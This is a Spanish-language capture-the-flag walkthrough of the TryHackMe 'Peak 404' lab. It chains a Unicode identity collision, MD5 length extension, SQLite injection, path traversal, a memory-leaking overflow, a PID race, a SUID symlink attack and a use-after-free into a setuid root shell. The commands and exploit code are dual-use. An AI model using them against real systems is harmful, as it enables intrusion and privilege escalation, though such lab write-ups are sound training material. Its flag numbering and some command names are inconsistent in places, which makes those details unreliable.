# Peak 404

| **Dificultad** | Hard | **Tipo** | Sidequest (Boot2Root) | **Slug** | `sq7-peak404-hb8ahdfo` | | **Link** | [TryHackMe](https://tryhackme.com/room/sq7-peak404-hb8ahdfo) | | **Sección** | Advent of Cyber Tryhackme / Sidequest | | **Fuente** | texto oficial THM + guía PT-BR de RenatoCDM + anotaciones propias | | **Componentes** | Unicode normalization / ID collision / MD5 length extension / SQLite injection / Path traversal / HMAC-SHA256 / MST1 protocol / PID race / Git pack recovery / SUID symlink cache / Key Lock use-after-free / Race condition | | **Impacto** | Sidequest 7 del AoC 2026: escalar por dos caminos (RED y BLUE) entre sí, obtener permisos en dos camperos de altura (High Camp RED/BLUE) y vencer el Key Lock en la cima para recuperar siete flags |

> **Icono de la sala:** `007 sidequest 7 - Peak 404.png` (2700x2700, descargado del CDN oficial de TryHackMe).

---

**Contexto:** El desafío divide la escalada entre los caminos RED y BLUE y exige intercambio de datos entre ambos. El Permit Office en `http://IP:8443/` asocia cada camino al IP de origen, sin crear cookie; por tanto RED y BLUE se rescatan desde dos IPs VPN distintas. La intranet en `:8080` contiene el flujo de cadastro/login, el RoutePlanner en `:9200`, el colector de sensores en `:9100` y la administración en `:9101`. Cada capa entrega un "permit" guardado como texto tras el chunk `IEND` de un PNG; los permits se canjean en el Permit Office desde el IP del camino correspondiente.

> **Nota sobre discrepancias de flags entre fuentes:** dos write-ups públicos difieren en la flag 3 (`peak404_camp_red_6cdb89b25060` vs `peak404_camp_red_6cdb09b25060`) y la flag 6 (`peak404_blue_rope_engineer_e38359c97d46` vs `peak404_blue_rope_engineer_e30359c97d46`). Las fuentes consultadas no permiten dirimir cuál corresponde a cada instancia activa; lee el valor exacto de tu propia sala.

---

## Solucionario

### Sidequest 7: Peak 404

**Explicación:** Se usan dos perfiles VPN con direcciones distintas para alcanzar RED y BLUE por separado (el Permit Office vincula cada camino al IP de origen). En la intranet (`:8080`), el registro acepta un punto Unicode de ancho completo `.` (U+FF0E); al normalizarse se convierte en `.` y se trata el nuevo registro como `expedition.lead`, creando una colisión de identidad. El permiso RED se recupera del texto tras `IEND` del PNG del reporte. El camino BLUE usa una cookie firmada con `MD5(secret || payload)` vulnerable a *length extension*; se añade `&role=quartermaster` y se descarga el PNG del permit BLUE. El permit BLUE abre el RoutePlanner (`:9200`), vulnerable a inyección SQLite en el campo `<name>` de rutas GPX; se extrae `station_serial` y `enroll_secret_fragment` de la tabla `stations`, y se recoge el permit del Camp Blue mediante un path traversal en `/aim/references` firmado con HMAC-SHA256. El permit RED abre el colector de sensores (`:9100`) y la administración (`:9101`); un `SUBMIT` con `payload_len=0` y `sample_count=8192` provoca overflow de 16 bits y entrega 65536 bytes de memoria, de donde se recupera la clave de mira `aim-hmac-key/v3`. Con el serial y el secreto del Camp Blue se calcula el token de inscripción y se envía `ENROLL` + `DIAG` por TCP a `:9101`, obteniendo un PNG Base64 con el permit del Camp Red. High Camp BLUE abre SSH en `:2202`; se copia la clave pública a `/opt/blue-archive/incoming/operator.pub` y se gana la carrera de PID contra `maintctl` mediante `sq7_maint_pid_race.c`. High Camp Red abre SSH en `:2201`; se recupera `keys/maint-op.key` de un pack Git sin índice con `git index-pack`, se crea un template `.pub` y un symlink `.pub.norm` hacia `authorized_keys` de `engineer-red`, y se importa con `sensorctl --install`. En la cima, el Key Lock (`127.0.0.1:9400` RED y `:9401` BLUE) requiere dos `TURN summit` en una ventana de 12 ms; se explota un use-after-free en `malloc(0x50)` para escapar del sandbox y leer la flag final.

> **Nota:** las flags completas aparecen como `THM{pea...}` en la guía oficial; se omiten para preservar el ejercicio. Lee los valores de tu propia instancia.

#### 1. Preparación de la VPN

Confirma que la interfaz VPN está activa y que el Permit Office en `http://IP:8443/` y la intranet en `:8080` responden. RED y BLUE se asocian al IP de origen, así que se necesitan dos direcciones VPN distintas (dos perfiles o dos personas):

```bash
export TARGET='IP_DE_LA_LAB_MACHINE'
```

Ejemplo con dos túneles en la misma Kali:

```bash
# usuario común: BLUE, tun1
ip route get "$TARGET"
# root: RED, tun2 (ruta en tabla 123)
sudo ip route replace RED_DE_LA_LAB/12 via GATEWAY_VPN dev tun1
sudo ip route add "${TARGET}/32" via GATEWAY_VPN dev tun2 table 123
sudo ip rule add uidrange 0-0 lookup 123 priority 1000
sudo ip route get "$TARGET" uid 0
```

Si ambos perfiles reciben el mismo IP, no los mantenga conectados simultáneamente.

#### 2. RED: colisión tras normalización del nombre

Abre la intranet en `:8080` y observa el flujo de cadastro/login. El formulario de cadastro acepta un punto Unicode de ancho completo `.` (U+FF0E). Regístrate como `expedition.lead` con una contraseña elegida para el laboratorio. Al normalizar Unicode, la aplicación transforma ese carácter en `.` y trata el nuevo cadastro como `expedition.lead`. La diferencia entre la validación del nombre en el cadastro y su uso posterior crea la colisión de identidad.

Inicia sesión con las credenciales creadas, confirma la identidad presentada por la aplicación y abre el reporte antes restringido. Descarga el PNG proporcionado por el reporte. La imagen sigue siendo válida pero contiene datos adicionales **después del chunk `IEND`**. Extrae esa cola para recuperar el permit RED:

```python
from pathlib import Path
import sys

data = Path(sys.argv[1]).read_bytes()
assert data.startswith(b"\x89PNG\r\n\x1a\n")
offset = 8

while offset + 12 <= len(data):
    size = int.from_bytes(data[offset:offset + 4], "big")
    kind = data[offset + 4:offset + 8]
    offset += 12 + size
    if kind == b"IEND":
        print(data[offset:].decode("utf-8", errors="replace"))
        break
else:
    raise ValueError("Chunk IEND no encontrado")
```

Guarda el trecho como `extraer_cauda_png.py` y ejecuta `python3 extraer_cauda_png.py <PNG_DEL_REPORTE>`. Confía el valor `THM{...}` o el permit correspondiente en el texto extraído, sin basarte solo en la imagen renderizada.

> **Flag 1 (base RED):** leer del PNG tras `IEND` en tu instancia.

#### 3. BLUE: extensión de longitud en la cookie

Entra en la misma intranet con la cuenta de visitante indicada en el reporte de onboarding (`guest` / `summit-guest`) e inspecciona la cookie de sesión. Tiene dos campos separados por punto:

```text
base64url(payload).MD5(secret || payload)
```

Decodifica el primer campo con Base64URL para verificar el payload y guarda los **bytes exactos** usados en la firma. El servidor usa MD5 con un secreto prefixado de 16 bytes, por lo que es posible una *length extension* sin conocer el secreto. Añade `&role=quartermaster` al payload mediante esta técnica, preservando el relleno MD5 entre el payload original y el sufijo:

```bash
hash_extender --format md5 \
  --data '<PAYLOAD_ORIGINAL>' \
  --signature '<MD5_ORIGINAL>' \
  --append '&role=quartermaster' \
  --secret 16
```

El script `sq7_md5ext.py` reproduce la extensión y prueba la longitud del secreto sin instalar `hash_extender`:

```bash
python3 scripts/sq7_md5ext.py "http://${TARGET}:8080"
```

Usa la nueva secuencia **binaria** producida por la herramienta, incluidos los bytes de relleno, como entrada para Base64URL; no codifiques literalmente los escapes `\xNN`. Monta la cookie con el nuevo resumen. Al enviarla de vuelta a la intranet, accede a `/quartermaster/permit`. La identidad sigue verificándose en el servidor, pero la autorización de la tienda lee el último `role` de la cookie forjada. La falla está en el uso de `MD5(secret || payload)` como firma; HMAC no permite esta extensión.

Descarga el PNG del permit BLUE y extrae los bytes tras `IEND` con el mismo procedimiento usado en RED. Guarda el permit junto con la identificación del lado al que pertenece.

> **Flag 2 (base BLUE):** leer del PNG tras `IEND` en tu instancia.

#### 4. Camp Blue: inyección SQL y referencia del permit

El permit BLUE abre el RoutePlanner en `:9200`. Lee `/docs`. `POST /routes/upload` acepta rutas GPX; un agregador procesa los nombres de los waypoints cada 30 segundos. El campo `<name>` es interpolado en una consulta SQLite. Una comilla aislada resulta en `failed`, mientras que una condición booleana terminada con `-- ` aparece en `/summary` como `indexed` (verdadero) o `no match` (falso):

```xml
<gpx version="1.1">
  <wpt lat="0" lon="0"><name>teste' OR (1=1) -- </name></wpt>
</gpx>
```

Para extraer texto sin depender de errores SQL, prueba cada bit de `unicode(substr((CONSULTA),POS,1))`. El agregador considera los **128 waypoints más recientes** por ciclo; 16 posiciones × 8 bits caben en un lote. El script `sq7_blue_sqli.py` genera y decodifica esos lotes:

```bash
python3 scripts/sq7_blue_sqli.py --base "http://${TARGET}:9200" upload tables 1 16
python3 scripts/sq7_blue_sqli.py --base "http://${TARGET}:9200" decode <PREFIXO>
```

Enumera `sqlite_master` y `pragma_table_info('stations')`. La tabla `stations` contiene `station_serial` y `enroll_secret_fragment`. Usa una consulta para el valor, aumentando el desplazamiento en bloques de 16 caracteres hasta completar el secreto hexadecimal de 64 caracteres. Entrega el serial y el secreto al camino RED para la inscripción en el servicio de sensores.

El RoutePlanner acepta `dir=..` en `/aim/references`, revelando `../permit-l2-blue.png` fuera del directorio esperado. La descarga no es directa: `/aim/publish` copia la referencia a un boletín público, siempre que la solución tenga un HMAC-SHA256 válido. Pide al camino RED la clave de mira emitida por `sensord` y verifica su huella dactilar en `/aim/key`. Firma los **bytes exactos** del JSON compacto enviado en el campo `solution`:

```python
import hashlib, hmac, json

solution = json.dumps({"station": 4291, "azimuth_mrad": 1180,
                       "reference": "../permit-l2-blue.png"},
                      separators=(",", ":"))
mac = hmac.new(bytes.fromhex("<CLAVE_DE_MIRA_HEX>"),
               solution.encode(), hashlib.sha256).hexdigest()
print(solution, mac)
```

Envía `solution` y `mac` por formulario a `POST /aim/publish`; sigue la URL del boletín devuelta y descarga `/reference`. Extrae la cola del PNG tras `IEND` para obtener el permit del Camp Blue. Canjéalo en el Permit Office desde el **IP BLUE**.

> **Flag 3 (Camp Red)** y **flag 4 (Camp Blue):** leer de los PNG tras `IEND` en tu instancia.  
> Nota: fuentes públicas difieren en `camp_red` (`6cdb89b25060` vs `6cdb09b25060`).

#### 5. Camp Red: protocolo MST1 e inscripción

El permit RED abre el colector de sensores en `:9100` y la administración en `:9101`. El banner del colector proporciona bytes para descargar la nota del protocolo y una captura PCAP. La nota describe un encabezado de 12 bytes, big endian: `MST1`, operación, flags, longitud del payload, conteo de muestras y serial de la estación. La captura muestra muestras de ocho bytes: serial (`u16`), canal (`u16`) y valor (`i32`).

Un registro `SUBMIT` (`op=0x02`) con `payload_len=0` y `sample_count=8192` provoca overflow en la validación de 16 bits. La respuesta incluye 65536 bytes de memoria. Monta el encabezado con `struct.pack('>4sBBHHH', b'MST1', 2, 0, 0, 8192, serial)`; lee la respuesta como **12 bytes de encabezado, 4 bytes de longitud real big endian y el cuerpo con esa longitud**. El campo `payload_len` del encabezado de respuesta no es el tamaño real. Busca `aim-hmac-key/v3` en el cuerpo y recupera los 32 bytes de la clave de mira próximos a ese marcador. Verifica el prefijo SHA-256 de cuatro bytes con el fingerprint informado en `/aim/key` del Camp Blue; entrega esa clave al camino BLUE.

El servicio administrativo acepta `ENROLL <serial> <token>` y luego `DIAG`. El serial y el secreto vienen de la tabla `stations` del Camp Blue. El token es el primer grupo de 32 caracteres hexadecimales de `HMAC-SHA256`, con **clave igual al texto ASCII del secreto hexadecimal**, mensaje `station-<serial>`:

```python
import hashlib, hmac

serial = "<SERIAL_DEL_CAMP_BLUE>"
secret = "<SECRETO_HEX_DEL_CAMP_BLUE>"
token = hmac.new(secret.encode(), f"station-{serial}".encode(),
                 hashlib.sha256).hexdigest()[:32]
print(f"ENROLL {serial} {token}")
```

Envía `ENROLL` por una conexión TCP a `:9101`, espera `OK` y envía `DIAG` en la misma conexión. El diagnóstico entrega un PNG en Base64. Decodifícalo y extrae la cola tras `IEND` para obtener el permit del Camp Red. Canjéalo en el Permit Office desde el **IP RED**.

> **Flag 5 (High Camp RED):** leer del PNG tras `IEND` en tu instancia.

#### 6. High Camp Blue: clave de firma y mantenimiento

El permit L2 BLUE abre SSH en `:2202` para el usuario inicial informado por el Permit Office. Lee `~/NOTES.txt` y `/opt/blue-archive/doc/maintctl.7`. El binario antiguo `/opt/blue-archive/bin/cfg-sign` contiene la clave `cfg-sign/v2`, necesaria en el camino RED. Cópialo a Kali y examina la rutina que monta los 32 bytes. En la versión analizada, parte del `u32` en `0x4010` combinado por XOR con `0x2709dff9`; a cada byte actualiza un LCG por `v = v * 0x19660d + 0x3c6ef35f` (módulo `2^32`) y aplica XOR entre `rodata[0x2280+i]`, `i*0x3b` y `v>>24`. Verifica los offsets en tu copia y valida la clave reconstruida con `cfg-sign --verify` antes de enviarla al compañero. El camino BLUE, por su parte, necesita la clave `maint-op/v1` del repositorio RED para firmar una petición al socket de mantenimiento.

El servicio `maintctl` acepta `MAINT-RUN <pid> <mac>` en `/run/maintctl/maintctl.sock`. El MAC es HMAC-SHA256 sobre `MAINT-RUN <pid>`, sin newline, con los 32 bytes de la clave de mantenimiento. Verifica también el PID del proceso que se conecta; solo un PID que él atribuyó a un `maint-helper` está autorizado. El log de auditoría `/var/log/maintctl.audit` registra ese PID. Como la verificación usa solo el **número** y no la identidad del proceso, la reciclaje rápido de PIDs permite que otro proceso obtenga el mismo número mientras la autorización del helper sigue válida. En la ejecución analizada, unas **4096 forks en menos de dos segundos** alcanzaron el PID auditado.

Deja tu clave pública SSH en `/opt/blue-archive/incoming/operator.pub` antes de ejecutar el mantenimiento: el hook la instala en la cuenta `engineer-blue`. Copia al host BLUE el código `sq7_maint_pid_race.c`. Observa nuevos registros por `inotify`, calcula el HMAC para el PID recién autorizado, crea procesos hasta reciclar ese PID y hace solo el hijo con el PID correspondiente llamar al socket UNIX. Proporciona la clave `maint-op/v1` recuperada en el camino RED como **64 caracteres hexadecimales** en la línea de comando; ninguna clave está embebida en el código:

```bash
cc -O2 -Wall -Wextra -o /tmp/sq7_maint_pid_race sq7_maint_pid_race.c -lcrypto
/tmp/sq7_maint_pid_race '<64_HEX_DE_LA_CLAVE_MAINT_OP>'
```

Inicia el programa antes de la próxima creación del helper y confirma en el retorno `MATCH` que `MAINT-RUN` fue aceptado. Luego accede a `engineer-blue` con la clave privada correspondiente a la pública instalada y busca el PNG de la prueba.

> **Flag 6 (High Camp BLUE):** leer del PNG en el directorio personal de `engineer-blue` en tu instancia.  
> Nota: fuentes públicas difieren en `blue_rope_engineer` (`e38359c97d46` vs `e30359c97d46`).

#### 7. High Camp Red: caché de plantilla por symlink

El permit L2 RED abre SSH en `:2201` para el usuario inicial informado por el Permit Office. En `/opt/red-operator-kit/maint-tools.git` hay un *pack* Git órfano sin índice. Cópialo a una carpeta temporal y usa `git index-pack` para recuperar los objetos; un commit antiguo contiene `keys/maint-op.key`. Entrega los 32 bytes de esa clave al camino BLUE.

Para llegar a `engineer-red`, usa la clave `cfg-sign/v2` recibida del BLUE. El directorio `/var/lib/sensor/templates` es escribible por el grupo de la cuenta inicial. Crea allí una plantilla `<nombre>.pub` cuyo contenido es tu clave pública SSH. Luego crea `<nombre>.pub.norm` como symlink hacia `/home/engineer-red/.ssh/authorized_keys`. Calcula HMAC-SHA256, con los **bytes** de `cfg-sign/v2` como clave, sobre la ruta absoluta de la plantilla, y graba un bundle de importación:

```text
#!include /var/lib/sensor/templates/<nombre>.pub sig=<HMAC_HEX>
```

Ejecuta `sensorctl --import /tmp/<bundle>` en la cuenta inicial. El binario SUID escribe el caché `.norm` siguiendo el symlink, lo que instala tu clave pública en el `authorized_keys` de `engineer-red`. Entra por SSH con tu clave privada, lee el PNG en el directorio personal de la cuenta y extrae la cola después de `IEND` para obtener la flag de High Camp Red. Remueve la plantilla y el symlink temporales tras la lectura.

> **Flag 5 (alternativa High Camp RED):** leer del PNG tras `IEND` en tu instancia.

#### 8. Cima

Después de obtener `engineer-red` y `engineer-blue`, analiza el servicio Key Lock **en la propia máquina High Camp**. Las dos cuentas comparten `/tmp` y el reloj `time.monotonic_ns()` del host. El slot RED atiende en `127.0.0.1:9400`; el BLUE, en `127.0.0.1:9401`. Transfiere los cuatro scripts (scheduler, TURN y lectura de la fuga, NOTE BLUE, ABORT final RED) a un directorio accesible por ambas cuentas, preservando la subcarpeta `scripts/`. Todos los comandos se ejecutan **en High Camp**, en sesiones SSH distintas, a partir del directorio padre de `scripts/`.

Antes de cada ronda, remueve solo el archivo de *deadline* de esa ronda, inicia los procesos, espera **todos** impriman `ARMED` y entonces publica el *deadline*. Los ejemplos usan 6 segundos de preparación:

```bash
python3 scripts/sq7_keylock_schedule.py --file /tmp/sq7_turn_at_ns --delay 6
```

El Key Lock exige que los dos `TURN summit` lleguen en la misma ventana de **12 ms**. Una ronda de reconocimiento puede reproducir la apertura normal: en RED, ejecuta `python3 scripts/sq7_keylock_turn.py 9400 summit --deadline-file /tmp/sq7_turn_at_ns`; en BLUE, el mismo comando con puerto `9401`. Después de que ambos estén armados, programa `/tmp/sq7_turn_at_ns` con el comando anterior. Inspecciona la política `standard` de modo `0755` y las respuestas de los dos slots. Para la explotación, ejecuta las rondas siguientes en el orden indicado, usando un nuevo archivo de *deadline* cada una.

El análisis de `keylockd` revela un *use after free* en un objeto de `malloc(0x50)`: tras llegar al estado `BOTH`, el daemon duerme unos **4 ms** antes de volver a usar el objeto. Ese intervalo, el `ABORT` del socio libera el objeto; `NOTE` en el **mismo socket e hilo** lo realoca. Cada carrera necesita **dos TURN simultáneos**, RED y BLUE, para alcanzar `BOTH` antes del ABORT/NOTE en un tercer socket. Primero obtiene la base PIE con una `NOTE` de 48 bytes. En sesiones separadas, ejecuta los tres procesos y, cuando todos muestren `ARMED`, programa `/tmp/sq7_pie_at_ns`:

```bash
# RED, en engineer-red
python3 scripts/sq7_keylock_turn.py 9400 leak --leak-size 48 --deadline-file /tmp/sq7_pie_at_ns

# BLUE, en engineer-blue: segundo TURN, mismo deadline
python3 scripts/sq7_keylock_turn.py 9401 leak --deadline-file /tmp/sq7_pie_at_ns

# BLUE, en otra sesión engineer-blue: ABORT y NOTE en el mismo socket
python3 scripts/sq7_keylock_blue_note.py --size 48 --offset-ns 2000000 \
  --deadline-file /tmp/sq7_pie_at_ns

# En otra sesión de High Camp, después de que todos estén armados
python3 scripts/sq7_keylock_schedule.py --file /tmp/sq7_pie_at_ns --delay 6
```

Los dos `TURN leak` llegan en el instante marcado; el segundo proceso BLUE envía `ABORT` y `NOTE` de 48 bytes 2 ms después. El script RED localiza los seis bytes tras el marcador y calcula `PIE_BASE = LEAK_PTR - 0x5be0`. Si el marcador no aparece, repita con un nuevo *deadline*; la carrera depende de la programación.

**Solo entonces** hace la fuga del bloque heap H3. Remueva cualquier `/tmp/sq7_fake_policy_hex` antiguo para que el handler BLUE no prosiga antes de tiempo. Ejecute:

```bash
# RED, en engineer-red
python3 scripts/sq7_keylock_turn.py 9400 leak --leak-size 32 --deadline-file /tmp/sq7_heap_at_ns

# BLUE, en engineer-blue: segundo TURN, mismo deadline
python3 scripts/sq7_keylock_turn.py 9401 leak --deadline-file /tmp/sq7_heap_at_ns

# BLUE, en otra sesión engineer-blue: mantener esta sesión abierta
python3 scripts/sq7_keylock_blue_note.py --size 32 --offset-ns 1000000 \
  --deadline-file /tmp/sq7_heap_at_ns --policy-file /tmp/sq7_fake_policy_hex

# Después de que todos estén armados
python3 scripts/sq7_keylock_schedule.py --file /tmp/sq7_heap_at_ns --delay 6
```

RED calcula `H3_POLICY_ADDR = LEAK_PTR - 0x38`. Guarda la dirección **de la ejecución actual** y mantenga el proceso BLUE abierto, esperando la política falsa. No ejecute otra `NOTE` de fuga después de esta etapa, pues puede liberar o reemplazar el bloque H3.

Monte la política de 32 bytes con los punteros relativos a la PIE fugada. El modo `0o4755` es el objetivo; los demás campos reproducen el layout observado en el binario. Cree `/tmp/sq7_fake_policy_hex` **solo después** de calcular las direcciones de la ejecución actual, para liberar la sesión BLUE que espera. Ella envía `NOTE 00` y luego `NOTE <hex>` en el mismo socket, realocando el bloque H3 con la política falsa:

```bash
python3 - <<'PY'
from pathlib import Path
import os
import struct

pie = int('<PIE_BASE_HEX>', 16)
policy = struct.pack('<QIII4xQ', pie + 0x40c9, 0, 0, 0o4755, pie + 0x4169)
assert len(policy) == 32
destination = Path('/tmp/sq7_fake_policy_hex')
temporary = destination.with_name(destination.name + '.tmp')
temporary.write_text(policy.hex() + '\n', encoding='ascii')
os.replace(temporary, destination)
PY
```

En la última ronda, RED y BLUE envían `TURN summit` en el *deadline* y otro socket RED envía `ABORT` seguido de `NOTE` de **56 bytes** 1 ms después. El ABORT y NOTE deben estar en el mismo socket RED. El script RED monta un objeto TURN falso con magic `0x4b45594c4f434b32`, estado `BOTH`, `name_ptr = PIE_BASE + 0x40c9` y puntero de política igual a `H3_POLICY_ADDR`. Inicie los tres comandos, espere todos impriman `ARMED` y programa `/tmp/sq7_final_at_ns`:

```bash
# BLUE, en engineer-blue
python3 scripts/sq7_keylock_turn.py 9401 summit --deadline-file /tmp/sq7_final_at_ns

# RED, en engineer-red: primer TURN
python3 scripts/sq7_keylock_turn.py 9400 summit --deadline-file /tmp/sq7_final_at_ns

# RED, en otra sesión engineer-red: ABORT y NOTE en el mismo socket
python3 scripts/sq7_keylock_final_abort.py --pie '<PIE_BASE_HEX>' \
  --h3 '<H3_POLICY_ADDR_HEX>' --deadline-file /tmp/sq7_final_at_ns

# Después de que todos estén armados
python3 scripts/sq7_keylock_schedule.py --file /tmp/sq7_final_at_ns --delay 6
```

Confirma que `/usr/local/bin/beacon-release` recibió modo `4755` con `stat -c '%a %U:%G %n' /usr/local/bin/beacon-release`. Ese binario asume UID/GID 0 y ejecuta `bash -p` leyendo comandos de stdin. Desde Kali, con la clave de `engineer-red`, la invocación a continuación ejecuta `id` y busca la prueba en la cola de `/root/flag5.png`. El texto de la flag queda fuera del guía; para una extracción exacta, localiza el fin de `IEND` como en los PNG anteriores:

```bash
printf 'id\ntail -c 120 /root/flag5.png | strings\n' | \
  ssh -i <CLAVE_PRIVADA_RED> -p 2201 -o IdentitiesOnly=yes \
  engineer-red@<HOST_HIGH_CAMP> '/usr/local/bin/beacon-release'
```

En la sala, las preguntas aparecen en el orden: base RED, base BLUE, Camp Red, Camp Blue, High Camp Red, High Camp Blue y cima.

> **Flag 7 (cima):** leer de `/root/flag5.png` tras `IEND` en tu instancia.

---

| # | Pregunta | Respuesta |
| --- | --- | --- |
| 1 | What is the RED path's base permit flag? | `THM{...}` (tu instancia) |
| 2 | What is the BLUE path's base permit flag? | `THM{...}` (tu instancia) |
| 3 | What is the Camp Red permit flag? | `THM{...}` (ver nota de discrepancia) |
| 4 | What is the Camp Blue permit flag? | `THM{...}` (tu instancia) |
| 5 | What is the High Camp Red flag (engineer-red)? | `THM{...}` (tu instancia) |
| 6 | What is the High Camp Blue flag (engineer-blue)? | `THM{...}` (ver nota de discrepancia) |
| 7 | What is the summit flag? | `THM{...}` (tu instancia) |

---

**Metodología:**

1. Usar dos IPs VPN distintas para RED y BLUE (Permit Office asocia por IP de origen)
2. RED: registrar con punto Unicode U+FF0E → colisión `expedition.lead` → leer reporte → extraer texto tras `IEND` del PNG (flag 1)
3. BLUE: cookie `MD5(secret || payload)` → *length extension* añadiendo `&role=quartermaster` → `/quartermaster/permit` → extraer texto tras `IEND` del PNG (flag 2)
4. Camp Blue: SQLi SQLite en GPX `<name>` → extraer `station_serial` y `enroll_secret_fragment` → path traversal `/aim/references` + HMAC-SHA256 → `/aim/publish` → extraer texto tras `IEND` del PNG (flag 4)
5. Camp Red: `SUBMIT` MST1 con `payload_len=0` y `sample_count=8192` → overflow 16 bits → 65536 bytes de memoria → clave `aim-hmac-key/v3` → `ENROLL` + `DIAG` en `:9101` → PNG Base64 → extraer texto tras `IEND` (flag 3)
6. High Camp Blue: SSH `:2202` → clave pública en `/opt/blue-archive/incoming/operator.pub` → carrera de PID contra `maintctl` (`sq7_maint_pid_race.c`) → SSH `engineer-blue` → leer PNG (flag 6)
7. High Camp Red: SSH `:2201` → `git index-pack` en `maint-tools.git` → `keys/maint-op.key` → template `.pub` + symlink `.pub.norm` → `sensorctl --import` → SSH `engineer-red` → leer PNG (flag 5)
8. Cima: Key Lock `:9400`/`:9401` → dos `TURN summit` en ventana de 12 ms → use-after-free `malloc(0x50)` → fuga PIE → fuga heap H3 → política falsa modo `0o4755` → `TURN summit` final → `beacon-release` setuid → leer `/root/flag5.png` (flag 7)

Scripts de apoyo (en `scripts/`): `sq7_md5ext.py`, `sq7_blue_sqli.py`, `sq7_maint_pid_race.c`, `sq7_keylock_schedule.py`, `sq7_keylock_turn.py`, `sq7_keylock_blue_note.py`, `sq7_keylock_final_abort.py`, `sq7_md5ext.py`.

**Learning chain:** dos VPN (RED/BLUE) → colisión Unicode `expedition.lead` → permit base RED (flag 1) → `length extension` MD5 cookie → permit base BLUE (flag 2) → SQLi GPX → serial/secreto `stations` → path traversal + HMAC → permit Camp Blue (flag 4) → MST1 overflow → clave mira → `ENROLL/DIAG` → permit Camp Red (flag 3) → High Camp Blue SSH + PID race → `engineer-blue` (flag 6) → High Camp Red Git pack + symlink SUID → `engineer-red` (flag 5) → Key Lock use-after-free → `beacon-release` setuid → flag cima (flag 7)

**Lección:** *La normalización de nombres de usuario con caracteres Unicode de ancho completo puede crear colisiones de identidad que otorgan acceso a reportes restringidos. Firmar cookies con `MD5(secret || payload)` es vulnerable a *length extension*; HMAC no lo es. Cargar YAML o GPX con parsers no seguros permite inyección SQL y path traversal. Los protocolos binarios con longitudes de 16 bits sin validación pueden desbordar y entregar memoria del proceso. Las carreras de reciclaje de PID contra servicios que autorizan por número de PID rompen el aislamiento. Los symlinks en cachés de plantillas seguidos por binarios SUID instalan claves SSH arbitrarias. Los *use after free* en objetos heap permiten ejecutar código con privilegios elevados. Validar entradas, usar funciones criptográficas seguras, evitar reciclaje de PID autorizado, no seguir symlinks en operaciones privilegiadas y liberar correctamente objetos heap mitigan esta cadena.*

**MITRE ATT&CK:**

- T1190 - Exploit Public-Facing Application
- T1059.004 - Command and Scripting Interpreter: Unix Shell
- T1190 - Exploit Public-Facing Application (SQL injection / YAML)
- T1021.004 - Remote Services: SSH
- T1068 - Exploitation for Privilege Escalation
- T1552.001 - Unsecured Credentials: Credentials In Files
- T1548 - Abuse Elevation Control Mechanism
- T1055 - Process Injection

**Fuente:** [TryHackMe - Peak 404](https://tryhackme.com/room/sq7-peak404-hb8ahdfo) · [Guía PT-BR de RenatoCDM](https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/main/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-07-peak-404.md)

---

## ?? Descargo de Responsabilidad (Disclaimer)

Este contenido se presenta exclusivamente con fines académicos y educativos.

**Sin Afiliación:** Este espacio no posee ninguna alianza, asociación, patrocinio ni vinculación oficial con TryHackMe.
**Veracidad de los Datos:** La información aquí contenida tiene un propósito ilustrativo y formativo. Los datos, políticas, precios o características de los servicios mencionados pueden variar y no son decididos por TryHackMe en este contexto.
**Referencia Oficial:** Para obtener información precisa, oficial y actualizada, se recomienda encarecidamente visitar el sitio web oficial de TryHackMe (https://tryhackme.com).
**Uso ético:** No fomentamos ni nos responsabilizamos por el uso indebido de esta información fuera de fines educativos o profesionales legítimos.
